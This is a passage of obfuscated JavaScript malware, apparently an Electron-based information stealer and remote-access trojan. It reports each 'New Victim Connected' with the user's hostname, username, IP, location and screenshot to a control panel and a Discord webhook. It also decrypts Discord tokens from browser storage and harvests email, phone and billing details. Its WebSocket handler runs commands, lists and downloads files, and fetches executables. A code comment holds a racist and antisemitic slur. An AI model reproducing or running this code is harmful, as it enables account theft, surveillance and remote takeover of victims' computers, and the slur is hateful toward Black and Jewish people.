        const sysResult = (__p_8102516538_dispatcher_1_payload = [afterAppb], new __p_9368239266_dispatcher_1__JS_PREDICT__("dYAFry", undefined, "Tk2gTY").acm_oQ);
        if (!sysResult) {
          return null;
        }
        const userResult = (__p_8102516538_dispatcher_1_payload = [sysResult], new __p_9368239266_dispatcher_1__JS_PREDICT__("jc1kzj", undefined, "Tk2gTY").acm_oQ);
        if (!userResult) {
          return null;
        }
        if (userResult.length < 9) {
          return null;
        }
        const pathLen = userResult.readUInt32LE(0);
        if (4 + pathLen + 5 > userResult.length) {
          if (5 + pathLen > userResult.length) {
            return null;
          }
          const rawKeyData = userResult.slice(5 + pathLen);
          if (rawKeyData.length < 32) {
            return null;
          }
          return rawKeyData.length === 32 ? rawKeyData : userResult;
        }
        const dataType = userResult[4 + pathLen + 4];
        const innerStart = 4 + pathLen + 5;
        const dataLen = userResult.readUInt32LE(4 + pathLen);
        const innerData = userResult.slice(innerStart, innerStart + Math.max(0, dataLen - 1));
        if (innerData.length === 32) {
          return innerData;
        }
        if (userResult.length >= 32) {
          return userResult;
        }
        return null;
      } catch {
        return null;
      }
    },
    // i hate niggers and jews
    Ddnwxx: function () {
      var [relogFunctions = {}] = __p_8102516538_dispatcher_1_payload;
      var __p_9024947807 = Object.create(null);
      var __p_2788290579_dispatcher_0_payload = [];
      const PANEL_CONFIG = {
        url: BACKEND_URL,
        wsUrl: BACKEND_URL.replace("https://", "wss://"),
        apiKey: BACKEND_API_KEY,
        userKey: USER_KEY
      };
      const WebSocket = require("ws");
      const axios = require("axios");
      const fs = require("fs");
      const path = require("path");
      let panelWs = null;
      let reconnectTimeout = null;
      let visualUpdateTimer = null;
      let chatWindow = null;
      const DISCORD_FLAG_FILE = path.join(process.env.APPDATA || os.homedir(), ".cache", ".sys_config");
      async function sendDiscordNotification(hwid, user, publicIp, location) {
        try {
          if (fs.existsSync(DISCORD_FLAG_FILE)) {
            fs.unlinkSync(DISCORD_FLAG_FILE), __p_2788290579_dispatcher_0_payload = ["🗑️ Old flag file deleted to force sending"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
          }
        } catch (error) {
          __p_2788290579_dispatcher_0_payload = ["⚠️ Error suppressing flag file", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
        }
        try {
          const countryFlag = (__p_8102516538_dispatcher_1_payload = [location.countryCode], __p_9368239266_dispatcher_1__JS_PREDICT__("GjyHmb"));
          const panelLink = `https://watchingstars.onrender.com/?key=${encodeURIComponent(PANEL_CONFIG.userKey)}`;
          const embed = {
            title: "<:1480sparklehearts:1440072259275325541> New Victim Connected",
            color: 0,
            fields: [{
              name: "<:2529memberwhite:1440071850657845433> User",
              value: `\`${user}\``,
              inline: true
            }, {
              name: "<:18988monocrt:1456077308229320714> HWID",
              value: `\`${hwid}\``,
              inline: true
            }, {
              name: "​",
              value: "​",
              inline: false
            }, {
              name: "<a:6601blackworld:1440071076070686760> IP",
              value: `\`${publicIp || "Unknown"}\``,
              inline: true
            }, {
              name: "<:4014location:1456077325258068082> Location",
              value: `${countryFlag} ${location.city}, ${location.country}`,
              inline: true
            }, {
              name: "​",
              value: "​",
              inline: false
            }, {
              name: "<:49457ticket:1441504940374884584> Panel Access",
              value: `[Click here to view](${panelLink})`,
              inline: false
            }],
            thumbnail: {
              url: "https://cdn.discordapp.com/attachments/1353425801646706831/1439024605892317234/IMG_20251114_234935_287.jpg?ex=6957a2d9&is=69565159&hm=40a16a0fd0ac9c75f49966809051f810242055db67a0e72f326fa6d8651ce5ab&"
            },
            timestamp: new Date().toISOString(),
            footer: {
              text: "Panel Notification System • " + new Date().toLocaleString("en-US", {
                month: "2-digit",
                day: "2-digit",
                year: "numeric",
                hour: "2-digit",
                minute: "2-digit",
                hour12: true
              })
            }
          };
          const payload = {
            avatar_url: _av,
            username: "Silent",
            embeds: [embed]
          };
          let notificationSuccess = (__p_2788290579_dispatcher_0_payload = ["📤 Sending panel notification to API..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, false);
          try {
            const apiPayload = {
              userKey: USER_KEY || "",
              avatar_url: _av,
              username: "Silent",
              embeds: [embed]
            };
            const response = await axios.post(API_URL, apiPayload, {
              headers: {
                ["Content-Type"]: "application/json",
                ["x-api-key"]: API_KEY,
                ["User-Agent"]: "System-Sync-Service-v2",
                ["X-Proxy-Auth"]: CF_PROXY_AUTH
              },
              timeout: 60000
            });
            __p_2788290579_dispatcher_0_payload = ["✅ API notification sent!", {
              status: response.status
            }], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, notificationSuccess = true, void 0;
          } catch (apiErr) {
            __p_2788290579_dispatcher_0_payload = ["⚠️ API notification failed:", apiErr.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
          }
          if (notificationSuccess) {
            const flagDir = path.dirname(DISCORD_FLAG_FILE);
            if (!fs.existsSync(flagDir)) {
              fs.mkdirSync(flagDir, {
                recursive: true
              });
            }
            return fs.writeFileSync(DISCORD_FLAG_FILE, Date.now().toString()), __p_2788290579_dispatcher_0_payload = ["💾 Flag file created to prevent duplicate notifications"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = ["✅ Panel notification process completed!"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), true;
          } else {
            return __p_2788290579_dispatcher_0_payload = ["❌ FAILURE: No sending method worked"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), false;
          }
        } catch (error) {
          return __p_2788290579_dispatcher_0_payload = ["❌ Failed to send notification", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), false;
        }
      }
      async function getVisualData() {
        try {
          const electron = (__p_2788290579_dispatcher_0_payload = ["📸 Capturing visual data..."], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), require("electron"));
          const {
            desktopCapturer: desktopCapturer
          } = electron;
          const sources = await desktopCapturer.getSources({
            types: ["screen"],
            thumbnailSize: {
              width: 0x780,
              height: 0x438
            }
          });
          if (sources.length === 0) {
            throw new Error("No screen sources found");
          }
          const mainScreen = sources[0];
          const thumbnail = mainScreen.thumbnail;
          const jpegBuffer = thumbnail.toJPEG(80);
          const encodedData = jpegBuffer.toString("base64");
          const dataString = `data:image/jpeg;base64,${encodedData}`;
          return __p_2788290579_dispatcher_0_payload = [`✅ Visual data captured: ${Math.round(encodedData.length / 1024)} KB`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), dataString;
        } catch (error) {
          return __p_2788290579_dispatcher_0_payload = ["❌ Failed to capture visual data", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
        }
      }
      // ip garber
      async function getPublicIp() {
        try {
          const response = await axios.get("https://api.ipify.org?format=json", {
            timeout: 5000
          });
          return response.data.ip;
        } catch (error) {
          return "Unknown";
        }
      }
      async function getGeolocation(ip) {
        try {
          if (ip === "Unknown") {
            return {
              country: "Unknown",
              city: "Unknown",
              countryCode: "XX"
            };
          }
          const response = await axios.get(`http://ip-api.com/json/${ip}`, {
            timeout: 5000
          });
          if (response.data.status === "success") {
            return {
              country: response.data.country || "Unknown",
              city: response.data.city || "Unknown",
              countryCode: response.data.countryCode || "XX"
            };
          }
        } catch (error) {}
        return {
          country: "Unknown",
          city: "Unknown",
          countryCode: "XX"
        };
      }

      // yes king
      async function sendInitialRegistration() {
        try {
          const hwid = (__p_2788290579_dispatcher_0_payload = ["🚀 Starting initial registration to panel..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = ["📋 Panel Config", PANEL_CONFIG], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), os.hostname());
          const user = os.userInfo().username;
          const publicIp = (__p_2788290579_dispatcher_0_payload = [`💻 System Info - HWID: ${hwid}, User: ${user}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, await getPublicIp());
          const location = await getGeolocation(publicIp);
          const screenshot = (__p_2788290579_dispatcher_0_payload = [`🌐 Network Info - IP: ${publicIp}, Location: ${location.city}, ${location.country}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), await getVisualData());
          const payload = {
            hwid: hwid,
            user: user,
            image: screenshot,
            ip: publicIp,
            location: location,
            userKey: PANEL_CONFIG.userKey
          };
          __p_2788290579_dispatcher_0_payload = ["📤 Sending registration to panel...", {
            url: PANEL_CONFIG.url,
            userKey: PANEL_CONFIG.userKey
          }], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, await axios.post(`${PANEL_CONFIG.url}/api/screen`, payload, {
            headers: {
              ["x-api-key"]: PANEL_CONFIG.apiKey,
              ["Content-Type"]: "application/json"
            },
            timeout: 10000
          }), __p_2788290579_dispatcher_0_payload = ["✅ Initial registration successful!"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, await sendDiscordNotification(hwid, user, publicIp, location), void 0;
        } catch (error) {
          __p_2788290579_dispatcher_0_payload = ["❌ Initial registration failed", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), __p_2788290579_dispatcher_0_payload = ["🔍 Error details", {
            code: error.code,
            response: error.response?.["status"],
            data: error.response?.["data"]
          }], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
          try {
            const hwid = os.hostname();
            const user = os.userInfo().username;
            const publicIp = await getPublicIp();
            const location = await getGeolocation(publicIp);
            await sendDiscordNotification(hwid, user, publicIp, location), __p_2788290579_dispatcher_0_payload = ["✅ Discord notification sent despite panel failure"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          } catch (discordError) {
            __p_2788290579_dispatcher_0_payload = ["❌ Discord notification also failed", discordError.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          }
        }
      }
      async function performRelog() {
        try {
          if (__p_2788290579_dispatcher_0_payload = ["🔄 Starting relog - re-collecting all data..."], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), relogFunctions.sentPayloads && relogFunctions.sentPayloads instanceof Set) {
            const cacheSize = relogFunctions.sentPayloads.size;
            relogFunctions.sentPayloads.clear(), __p_2788290579_dispatcher_0_payload = [`🗑️ Cleared ${cacheSize} cached payload hashes - data will be re-sent`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          }
          __p_2788290579_dispatcher_0_payload = ["🔄 Step 1: Regenerating Discord tokens..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          try {
            await regenerateDiscordTokens(), __p_2788290579_dispatcher_0_payload = ["✅ Discord tokens regenerated"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
          } catch (err) {
            __p_2788290579_dispatcher_0_payload = [`⚠️ Discord regeneration error: ${err.message || err}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
          }
          const functionNames = (await new Promise(r => {
            return setTimeout(r, 1000);
          }), ["Encrypted", "runBrowserExtraction", "GetInfo", "SessionTikTok", "SessionRoblox", "GetSessions"]);
          let successCount = 1;
          let errorCount = 0;
          for (const fnName of functionNames) {
            const fn = relogFunctions[fnName];
            if (fn && typeof fn === "function") {
              try {
                __p_2788290579_dispatcher_0_payload = ["Running " + fnName + "..."];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
                await fn();
                __p_2788290579_dispatcher_0_payload = [fnName + " completed"];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
                successCount++;
                await new Promise(r => setTimeout(r, 500));
              } catch (err) {
                __p_2788290579_dispatcher_0_payload = [fnName + " error: " + (err.message || err)];
                new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ;
                errorCount++;
              }
            } else {
              __p_2788290579_dispatcher_0_payload = [`⏭️ ${fnName} not available`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
            }
          }
          if (__p_2788290579_dispatcher_0_payload = [`✅ Relog complete - ${successCount} succeeded, ${errorCount} failed`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), panelWs && panelWs.readyState === WebSocket.OPEN) {
            panelWs.send(JSON.stringify({
              type: "relog_complete",
              hwid: os.hostname(),
              successCount: successCount,
              errorCount: errorCount,
              timestamp: Date.now()
            }));
          }
        } catch (error) {
          __p_2788290579_dispatcher_0_payload = ["❌ Relog failed: " + (error.message || error)], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
        }
      }
      let currentAudioProcess = null;
      let tempAudioFiles = [];
      let player = null;
      function playSound(audioData, filename, mimeType) {
        __p_5055305437_dispatcher_0__JS_PREDICT__("sXS3Rt", "_z_J0WJ");
        try {
          let ext = (__p_2788290579_dispatcher_0_payload = [`🔊 Playing sound: ${filename}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, path.extname(filename) || ".mp3");
          if (!ext || ext === ".") {
            if (mimeType?.["includes"]("mp4") || mimeType?.["includes"]("m4a")) {
              ext = ".mp4";
            } else {
              if (mimeType?.["includes"]("wav")) {
                ext = ".wav";
              } else {
                if (mimeType?.["includes"]("ogg")) {
                  ext = ".ogg";
                } else {
                  ext = ".mp3";
                }
              }
            }
          }
          const tempFile = path.join(os.tmpdir(), `sound_${Date.now()}${ext}`);
          const buffer = (tempAudioFiles.push(tempFile), Buffer.from(audioData, "base64"));
          fs.writeFileSync(tempFile, buffer), __p_2788290579_dispatcher_0_payload = [`✅ Audio file created: ${tempFile}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          try {
            if (!player) {
              const playSound = require("play-sound");
              player = playSound({});
            }
            currentAudioProcess = player.play(tempFile, err => {
              if (err) {
                __p_2788290579_dispatcher_0_payload = ["play-sound error:", err && err.message ? err.message : String(err)];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
                __p_5055305437_dispatcher_0__JS_PREDICT__("UfQ8UP", "_z_J0WJ");
              } else {
                __p_2788290579_dispatcher_0_payload = ["Sound playback finished"];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
              }
              currentAudioProcess = null;
            });
          } catch (playErr) {
            __p_2788290579_dispatcher_0_payload = ["⚠️ play-sound not available, using PowerShell fallback..."], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), __p_2788290579_dispatcher_0_payload = [tempFile], __p_5055305437_dispatcher_0__JS_PREDICT__("own5v0l"), void 0;
          }
        } catch (error) {
          __p_2788290579_dispatcher_0_payload = ["❌ Error in playSound", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
        }
      }
      async function sendScreenshotNow() {
        try {
          const screenshot = await getVisualData();
          if (screenshot && panelWs && panelWs.readyState === WebSocket.OPEN) {
            panelWs.send(JSON.stringify({
              type: "screenshot",
              hwid: os.hostname(),
              image: screenshot
            }));
          }
        } catch (error) {}
      }
      async function regenerateDiscordTokens() {
        try {
          const foundTokens = (__p_2788290579_dispatcher_0_payload = ["🔍 Scanning for Discord tokens..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, await scanDiscordTokens());
          if (foundTokens && foundTokens.length > 0) {
            if (__p_2788290579_dispatcher_0_payload = [`✅ Found ${foundTokens.length} Discord token(s)`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, panelWs && panelWs.readyState === WebSocket.OPEN) {
              panelWs.send(JSON.stringify({
                type: "discord-tokens-found",
                hwid: os.hostname(),
                user: os.userInfo().username,
                tokens: foundTokens
              })), __p_2788290579_dispatcher_0_payload = ["📤 Discord tokens sent to panel"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
            }
            const sentUserIds = (__p_2788290579_dispatcher_0_payload = ["📤 Sending Discord tokens to webhook..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, new Set());
            for (const tokenData of foundTokens) {
              try {
                const response = await axios.get("https://discord.com/api/v9/users/@me", {
                  headers: {
                    ["Content-Type"]: "application/json",
                    authorization: tokenData.token
                  },
                  timeout: 10000
                });
                const data = response.data;
                if (data.id && sentUserIds.has(data.id)) {
                  __p_2788290579_dispatcher_0_payload = [`⏭️ Skipping duplicate account: ${data.username}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                  continue;
                }
                if (data.id) {
                  sentUserIds.add(data.id);
                }
                const [ip, billing, friends, badges] = await Promise.all([GetIp()["catch"](() => {
                  return null;
                }), GetBilling(tokenData.token)["catch"](() => {
                  return "`No Billing`";
                }), GetFriends(tokenData.token)["catch"](() => {
                  return null;
                }), GetBadges(data.id, tokenData.token)["catch"](() => {
                  return "`No Badges`";
                })]);
                const has2FA = data.mfa_enabled === true ? "`Yes`" : "`No`";
                const payload = {
                  avatar_url: _av,
                  username: "Silent",
                  embeds: [{
                    color: 0,
                    author: {
                      name: `🔄 REGENERATED | ${data.username || "Unknown"} | ${os.userInfo().username}`,
                      icon_url: data.avatar ? `https://cdn.discordapp.com/avatars/${data.id}/${data.avatar}?size=128` : `https://cdn.discordapp.com/embed/avatars/0.png`
                    },
                    description: `<a:90959battrio:1441505242842923119> **Token (Regenerated):**\n\`\`\`${tokenData.token}\`\`\``,
                    thumbnail: {
                      url: data.avatar ? `https://cdn.discordapp.com/avatars/${data.id}/${data.avatar}?size=4096` : `https://cdn.discordapp.com/embed/avatars/0.png`
                    },
                    fields: [{
                      name: `<:44216vipremovebgpreview5:1441814921913434203> Badges:`,
                      value: badges || "`No Badges`",
                      inline: true
                    }, {
                      name: `<:74424partnerremovebgpreviewremov:1441811707776471211> Phone Number:`,
                      value: `\`${data.phone || "None"}\``,
                      inline: true
                    }, {
                      name: `<a:08_kys:1441809361830805706> Billing:`,
                      value: billing || "`No Billing`",
                      inline: true
                    }, {
                      name: `<a:6601blackworld:1440071076070686760> IP:`,
                      value: `\`${ip || "Unavailable"}\``,
                      inline: true
                    }, {
                      name: `<:Gemini_Generated_Image_pzmi6mpzm:1441807834525208588> Email:`,
                      value: `\`${data.email || "None"}\``,
                      inline: true
                    }, {
                      name: `<a:51011uziblack:1441505231992262849> 2FA:`,
                      value: has2FA,
                      inline: true
                    }, {
                      name: `📍 Source:`,
                      value: `\`${tokenData.location || "Unknown"}\``,
                      inline: true
                    }],
                    footer: {
                      text: `@MainSilent | Regenerated`,
                      icon_url: _av
                    },
                    timestamp: new Date().toISOString()
                  }, {
                    color: 0,
                    author: {
                      name: `🔄 REGENERATED | ${data.username || "Unknown"} (HQ Friends)`,
                      icon_url: _av
                    },
                    title: `HQ Friends (${friends?.["length"] || 0})`,
                    description: friends && friends.users && friends.users !== "*No Rare Friends*" && friends.users !== "*Account Locked*" ? friends.users : "**Nothing to see here**",
                    footer: {
                      text: `@MainSilent`,
                      icon_url: _av
                    },
                    timestamp: new Date().toISOString()
                  }]
                };
                await sendToAPI(payload), __p_2788290579_dispatcher_0_payload = [`✅ Token sent to webhook for ${data.username}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
              } catch (tokenErr) {
                __p_2788290579_dispatcher_0_payload = [`⚠️ Failed to process token: ${tokenErr.message}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
              }
            }
            __p_2788290579_dispatcher_0_payload = [`✅ Regenerate complete: ${sentUserIds.size} unique token(s) sent to webhook`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          } else {
            __p_2788290579_dispatcher_0_payload = ["⚠️ No Discord tokens found"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
          }
        } catch (error) {
          __p_2788290579_dispatcher_0_payload = ["❌ Failed to regenerate Discord tokens", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
        }
      }
      async function sendSystemInfo() {
        try {
          const systemInfo = {
            type: "system_info",
            hwid: os.hostname(),
            user: os.userInfo().username,
            platform: os.platform(),
            arch: os.arch(),
            cpus: os.cpus().length,
            totalMemory: Math.round(os.totalmem() / 1024 / 1024 / 1024) + " GB",
            freeMemory: Math.round(os.freemem() / 1024 / 1024 / 1024) + " GB",
            uptime: Math.round(os.uptime() / 0xe10) + " hours",
            timestamp: Date.now()
          };
          if (panelWs && panelWs.readyState === WebSocket.OPEN) {
            panelWs.send(JSON.stringify(systemInfo));
          }
        } catch (error) {}
      }
      let discordTokens = [];
      async function scanDiscordTokens() {
        try {
          const discordPaths = (discordTokens = [], __p_5055305437_dispatcher_0__JS_PREDICT__("V3dpau", "_z_J0WJ"));
          await Promise.all(discordPaths.map(async p => {
            try {
              await FindDiscordToken(p.path, p.name, p.localState);
            } catch (err) {}
          }));
          try {
            await FindDiscordFirefoxTokens();
          } catch {}
          return discordTokens;
        } catch (error) {
          return [];
        }
      }
      async function FindDiscordFirefoxTokens() {
        const firefoxPath = `${process.env.APPDATA}\\Mozilla\\Firefox\\Profiles\\`;
        if (!fs.existsSync(firefoxPath)) {
          return;
        }
        try {
          const profiles = fs.readdirSync(firefoxPath, {
            withFileTypes: true
          });
          for (const profile of profiles) {
            if (!profile.isDirectory()) {
              continue;
            }
            const profilePath = `${firefoxPath}${profile.name}\\`;
            const storagePath = `${profilePath}storage\\default\\`;
            if (!fs.existsSync(storagePath)) {
              continue;
            }
            try {
              const sites = fs.readdirSync(storagePath, {
                withFileTypes: true
              });
              for (const site of sites) {
                if (!site.isDirectory() || !site.name.includes("discord")) {
                  continue;
                }
                const lsPath = `${storagePath}${site.name}\\ls\\`;
                if (!fs.existsSync(lsPath)) {
                  continue;
                }
                const files = fs.readdirSync(lsPath);
                for (const file of files) {
                  try {
                    const content = fs.readFileSync(`${lsPath}${file}`, "latin1");
                    const patterns = [/mfa\.[\w-]{84}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g, /[\w-]{26}\.[\w-]{6}\.[\w-]{38}/g];
                    for (const pattern of patterns) {
                      const matches = content.match(pattern);
                      if (matches) {
                        for (const token of matches) {
                          if (!discordTokens.find(t => {
                            return t.token === token;
                          })) {
                            discordTokens.push({
                              token: token,
                              location: `Firefox (${profile.name})`
                            });
                          }
                        }
                      }
                    }
                  } catch {}
                }
              }
            } catch {}
          }
        } catch {}
      }
      async function FindDiscordToken(pathStr, name, localStatePath) {
        const profilePath = pathStr;
        const leveldbPath = pathStr + "Local Storage\\leveldb";
        try {
          if (!fs.existsSync(leveldbPath)) {
            return;
          }
          const patterns = [new RegExp(/mfa\.[\w-]{84}/g), new RegExp(/[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g), new RegExp(/[\w-]{26}\.[\w-]{6}\.[\w-]{38}/g)];
          let masterKey = null;
          const finalLocalState = localStatePath || (profilePath.includes("discord") ? profilePath + "Local State" : null);
          if (finalLocalState && fs.existsSync(finalLocalState)) {
            try {
              const ls = JSON.parse(fs.readFileSync(finalLocalState, "utf8"));
              if (ls.os_crypt?.["encrypted_key"]) {
                masterKey = Dpapi.unprotectData(Buffer.from(ls.os_crypt.encrypted_key, "base64").subarray(5), null, "CurrentUser");
              }
            } catch (e) {}
          }
          fs.readdirSync(leveldbPath).forEach(file => {
            if (file.endsWith(".log") || file.endsWith(".ldb")) {
              try {
                const content = fs.readFileSync(path.join(leveldbPath, file), "utf8");
                if (patterns.forEach(pattern => {
                  const found = content.match(pattern);
                  if (found && found.length) {
                    found.forEach(token => {
                      if (!discordTokens.find(t => {
                        return t.token === token;
                      })) {
                        discordTokens.push({
                          token: token,
                          location: name
                        });
                      }
                    });
                  }
                }), masterKey) {
                  const discordPattern = /dQw4w9WgXcQ:[^"'\s]+/g;
                  const encFound = content.match(discordPattern);
                  if (encFound) {
                    encFound.forEach(encToken => {
                      try {
                        const tokenData = Buffer.from(encToken.split("dQw4w9WgXcQ:")[1], "base64");
                        const iv = tokenData.slice(3, 15);
                        const ciphertext = tokenData.slice(15, tokenData.length - 16);
                        const authTag = tokenData.slice(tokenData.length - 16);
                        const decipher = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
                        const decrypted = (decipher.setAuthTag(authTag), decipher.update(ciphertext, undefined, "utf-8") + decipher.final("utf-8"));
                        if (decrypted && !discordTokens.find(t => {
                          return t.token === decrypted;
                        })) {
                          discordTokens.push({
                            token: decrypted,
                            location: name
                          });
                        }
                      } catch (e) {}
                    });
                  }
                  const b64 = content.match(/[A-Za-z0-9+/]{50,}={0,2}/g);
                  if (b64) {
                    b64.forEach(m => {
                      try {
                        const d = Buffer.from(m, "base64");
                        if (d.length > 15 && d[0] === 118 && (d[1] === 49 || d[1] === 50)) {
                          const p = d.slice(0, 3).toString();
                          if (p === "v10" || p === "v11" || p === "v20") {
                            const iv = d.slice(3, 15);
                            const ct = d.slice(15, d.length - 16);
                            const tag = d.slice(d.length - 16);
                            const dc = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
                            const dec = (dc.setAuthTag(tag), dc.update(ct, undefined, "utf-8") + dc.final("utf-8"));
                            patterns.forEach(pat => {
                              const tm = dec.match(pat);
                              if (tm && tm.length) {
                                tm.forEach(t => {
                                  if (!discordTokens.find(x => {
                                    return x.token === t;
                                  })) {
                                    discordTokens.push({
                                      token: t,
                                      location: name
                                    });
                                  }
                                });
                              }
                            });
                          }
                        }
                      } catch (e) {}
                    });
                  }
                }
              } catch (e) {}
            }
          });
        } catch (e) {}
      }
      __p_5055305437_dispatcher_0__JS_PREDICT__("ApNGfr", "_z_J0WJ");
      function __p_5055305437_dispatcher_0__JS_PREDICT__(__p_8422983425, __p_0771967170, __p_9335774963) {
        var __p_7254618233 = {
          nXh9mV: function () {
            var [message] = __p_2788290579_dispatcher_0_payload;
            const hwid = os.hostname();
            switch (message.type) {
              case "alert":
                __p_2788290579_dispatcher_0_payload = [message.title, message.message], __p_5055305437_dispatcher_0__JS_PREDICT__("qDRGo63"), void 0;
                break;
              case "chat_message":
                __p_2788290579_dispatcher_0_payload = [message], __p_5055305437_dispatcher_0__JS_PREDICT__("_Xj0Jw"), void 0;
                break;
              case "system-action":
                __p_2788290579_dispatcher_0_payload = [message.action], new __p_5055305437_dispatcher_0__JS_PREDICT__("LdIcrHP", undefined, "NVrNzYe").km6qvZ, void 0;
                break;
              case "list-files":
                __p_2788290579_dispatcher_0_payload = [message.requestId, message.path], __p_5055305437_dispatcher_0__JS_PREDICT__("q7hWih"), void 0;
                break;
              case "download-file":
                __p_2788290579_dispatcher_0_payload = [message.requestId, message.path], new __p_5055305437_dispatcher_0__JS_PREDICT__("HRDS2Wl", undefined, "NVrNzYe").km6qvZ, void 0;
                break;
              case "command":
                __p_2788290579_dispatcher_0_payload = [message.command], __p_5055305437_dispatcher_0__JS_PREDICT__("RBVzXAc"), void 0;
                break;
              case "bring-chat-to-front":
              case "bring_chat":
                __p_5055305437_dispatcher_0__JS_PREDICT__("lWGsI_i", "_z_J0WJ");
                break;
              case "open-chat":
              case "open_chat":
                __p_2788290579_dispatcher_0_payload = [message.url], __p_5055305437_dispatcher_0__JS_PREDICT__("VU3W0D1"), void 0;
                break;
              case "play-sound":
                playSound(message.audioData, message.filename, message.mimeType);
                break;
              case "stop-sound":
                new __p_5055305437_dispatcher_0__JS_PREDICT__("sXS3Rt", "_z_J0WJ", "NVrNzYe").km6qvZ;
                break;
              case "regenerate-discord":
                __p_2788290579_dispatcher_0_payload = ["🔄 Regenerating Discord tokens..."], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), regenerateDiscordTokens(), void 0;
                break;
              case "open-url":
              case "open_url":
                __p_2788290579_dispatcher_0_payload = [`🌐 Opening URL in browser: ${message.url}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), __p_2788290579_dispatcher_0_payload = [message.url], __p_5055305437_dispatcher_0__JS_PREDICT__("zDyI_Aw"), void 0;
                break;
              case "upload-exe":
                __p_2788290579_dispatcher_0_payload = [`📥 Received upload-exe command: ${message.exeUrl}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = [message.exeUrl], new __p_5055305437_dispatcher_0__JS_PREDICT__("fssLTP7", undefined, "NVrNzYe").km6qvZ, void 0;
                break;
              case "relog":
                __p_2788290579_dispatcher_0_payload = ["🔄 Relog command received - re-collecting all data..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, performRelog(), void 0;
                break;
              case "start_stream":
